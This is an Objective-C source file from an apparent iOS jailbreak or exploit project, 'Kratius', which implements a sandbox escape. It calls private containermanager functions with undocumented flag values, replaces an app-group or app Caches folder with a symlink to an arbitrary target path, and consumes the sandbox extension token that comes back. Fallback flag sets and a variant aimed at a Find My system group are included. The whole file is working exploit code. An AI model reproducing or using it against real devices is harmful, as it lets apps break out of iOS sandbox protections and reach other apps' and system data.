//
//  worse_query.m — Kratius: iOS 27.2 flag set (0x8100000000) per Gester / WQ Files wiki.

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include "worse_query.h"

typedef void *vtool_xpc_object_t;
typedef vtool_xpc_object_t (*xpc_string_create_fn)(const char *);

static vtool_xpc_object_t vtool_xpc_string_create(const char *str) {
    static xpc_string_create_fn create_fn;
    static void *xpc_lib;
    if (!create_fn) {
        xpc_lib = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!xpc_lib) {
            xpc_lib = dlopen("/usr/lib/libxpc.dylib", RTLD_NOW | RTLD_LOCAL);
        }
        void *sym = dlsym(xpc_lib ? xpc_lib : RTLD_DEFAULT, "xpc_string_create");
        create_fn = (xpc_string_create_fn)sym;
    }
    return create_fn ? create_fn(str) : NULL;
}

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, vtool_xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

typedef struct {
    container_query_create_fn query_create;
    container_query_set_class_fn query_set_class;
    container_query_set_identifiers_fn query_set_group_identifiers;
    container_query_set_flags_fn query_set_flags;
    container_query_set_part_fn query_set_part;
    container_query_get_single_result_fn query_get_single_result;
    container_query_free_fn query_free;
    container_copy_sandbox_token_fn copy_sandbox_token;
    sandbox_extension_consume_fn consume_extension;
    void *mgr;
} kratius_mcm_api;

static bool kratius_load_mcm(kratius_mcm_api *api) {
    memset(api, 0, sizeof(*api));
    api->mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!api->mgr) return false;
    api->query_create = (container_query_create_fn)dlsym(api->mgr, "container_query_create");
    api->query_set_class = (container_query_set_class_fn)dlsym(api->mgr, "container_query_set_class");
    api->query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(api->mgr, "container_query_set_group_identifiers");
    api->query_set_flags = (container_query_set_flags_fn)dlsym(api->mgr, "container_query_operation_set_flags");
    api->query_set_part = (container_query_set_part_fn)dlsym(api->mgr, "container_query_operation_set_part");
    api->query_get_single_result = (container_query_get_single_result_fn)dlsym(api->mgr, "container_query_get_single_result");
    api->query_free = (container_query_free_fn)dlsym(api->mgr, "container_query_free");
    api->copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(api->mgr, "container_copy_sandbox_token");
    api->consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    return api->query_create && api->query_set_class && api->query_set_group_identifiers
        && api->query_set_flags && api->query_set_part && api->query_get_single_result
        && api->query_free && api->copy_sandbox_token && api->consume_extension;
}

static void kratius_unload_mcm(kratius_mcm_api *api) {
    if (api->mgr) dlclose(api->mgr);
    memset(api, 0, sizeof(*api));
}

static void clean_symlink(NSString *group) {
    if (group == NULL) return;
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (!groupRoot) return;
    NSURL *caches = [groupRoot URLByAppendingPathComponent: @"Library/Caches"];
    [files removeItemAtURL: caches error: nil];
    [files createDirectoryAtURL: caches withIntermediateDirectories: false attributes: nil error: nil];
}

static int64_t kratius_consume_result(kratius_mcm_api *api, void *query, void *result) {
    if (!result) return -5;
    char *token = api->copy_sandbox_token(result);
    if (!token) return -6;
    int64_t handle = api->consume_extension(token);
    free(token);
    api->query_free(query);
    return handle;
}

// iOS 27.2 primary (bit 32 + 39), legacy forcequit sets, combined alt+32.
static const uint64_t kFlagCandidates[] = {
    0x0000008100000000ULL,
    0x0000008000000000ULL,
    0x0000000800000000ULL,
    0x0000000810000000ULL,
};

int64_t worse_query_with_flags(NSString *target, NSString *group, uint64_t flags, bool create_dir) {
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;
    }

    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (!groupRoot) return -1;
    NSString *caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];

    kratius_mcm_api api;
    if (!kratius_load_mcm(&api)) return -2;

    void *query = api.query_create();
    if (!query) {
        kratius_unload_mcm(&api);
        return -3;
    }

    vtool_xpc_object_t identifier = vtool_xpc_string_create(group.UTF8String);
    if (!identifier) {
        api.query_free(query);
        kratius_unload_mcm(&api);
        return -2;
    }

    api.query_set_class(query, 7);
    api.query_set_group_identifiers(query, identifier);
    api.query_set_part(query, 3);
    api.query_set_flags(query, flags);

    [files removeItemAtPath: caches error: nil];
    if ([files createSymbolicLinkAtPath: caches withDestinationPath: target error: nil] == false) {
        api.query_free(query);
        kratius_unload_mcm(&api);
        return -4;
    }

    void *result = api.query_get_single_result(query);
    int64_t code;
    if (!result) {
        code = -5;
        api.query_free(query);
    } else {
        code = kratius_consume_result(&api, query, result);
    }
    kratius_unload_mcm(&api);
    clean_symlink(group);
    return code;
}

int64_t worse_query_auto(NSString *target, NSString *group, bool create_dir) {
    int64_t last = -6;
    for (size_t i = 0; i < sizeof(kFlagCandidates) / sizeof(kFlagCandidates[0]); i++) {
        int64_t h = worse_query_with_flags(target, group, kFlagCandidates[i], create_dir);
        if (h >= 0) return h;
        last = h;
    }
    return last;
}

int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    uint64_t flags = alt_flags ? 0x0000000800000000ULL : 0x0000008000000000ULL;
    return worse_query_with_flags(target, group, flags, create_dir);
}

/// Class 13 direct system group (Find My managed) — may work without symlink on some builds.
static void clean_app_caches_symlink(void) {
    NSFileManager *files = [NSFileManager defaultManager];
    NSString *caches = [NSHomeDirectory() stringByAppendingPathComponent: @"Library/Caches"];
    [files removeItemAtPath: caches error: nil];
    [files createDirectoryAtPath: caches withIntermediateDirectories: true attributes: nil error: nil];
}

static int64_t worse_query_class2_with_flags(NSString *target, uint64_t flags, bool create_dir) {
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;
    }
    NSString *bundleId = [[NSBundle mainBundle] bundleIdentifier];
    if (!bundleId.length) return -1;

    NSString *caches = [NSHomeDirectory() stringByAppendingPathComponent: @"Library/Caches"];
    NSFileManager *files = [NSFileManager defaultManager];

    kratius_mcm_api api;
    if (!kratius_load_mcm(&api)) return -2;

    void *query = api.query_create();
    if (!query) {
        kratius_unload_mcm(&api);
        return -3;
    }

    vtool_xpc_object_t identifier = vtool_xpc_string_create(bundleId.UTF8String);
    if (!identifier) {
        api.query_free(query);
        kratius_unload_mcm(&api);
        return -2;
    }

    api.query_set_class(query, 2);
    api.query_set_group_identifiers(query, identifier);
    api.query_set_part(query, 3);
    api.query_set_flags(query, flags);

    [files removeItemAtPath: caches error: nil];
    if ([files createSymbolicLinkAtPath: caches withDestinationPath: target error: nil] == false) {
        api.query_free(query);
        kratius_unload_mcm(&api);
        clean_app_caches_symlink();
        return -4;
    }

    void *result = api.query_get_single_result(query);
    int64_t code;
    if (!result) {
        code = -5;
        api.query_free(query);
    } else {
        code = kratius_consume_result(&api, query, result);
    }
    kratius_unload_mcm(&api);
    clean_app_caches_symlink();
    return code;
}

int64_t worse_query_class2_auto(NSString *target, bool create_dir) {
    int64_t last = -6;
    for (size_t i = 0; i < sizeof(kFlagCandidates) / sizeof(kFlagCandidates[0]); i++) {
        int64_t h = worse_query_class2_with_flags(target, kFlagCandidates[i], create_dir);
        if (h >= 0) return h;
        last = h;
    }
    return last;
}

int64_t worse_query_class13_systemgroup(NSString *systemGroupId) {
    kratius_mcm_api api;
    if (!kratius_load_mcm(&api)) return -2;

    void *query = api.query_create();
    if (!query) {
        kratius_unload_mcm(&api);
        return -3;
    }

    vtool_xpc_object_t identifier = vtool_xpc_string_create(systemGroupId.UTF8String);
    if (!identifier) {
        api.query_free(query);
        kratius_unload_mcm(&api);
        return -2;
    }

    api.query_set_class(query, 13);
    api.query_set_group_identifiers(query, identifier);
    api.query_set_part(query, 3);
    api.query_set_flags(query, 0x0000008100000000ULL);

    void *result = api.query_get_single_result(query);
    int64_t code;
    if (!result) {
        code = -5;
        api.query_free(query);
    } else {
        code = kratius_consume_result(&api, query, result);
    }
    kratius_unload_mcm(&api);
    return code;
}

void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension =
        (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}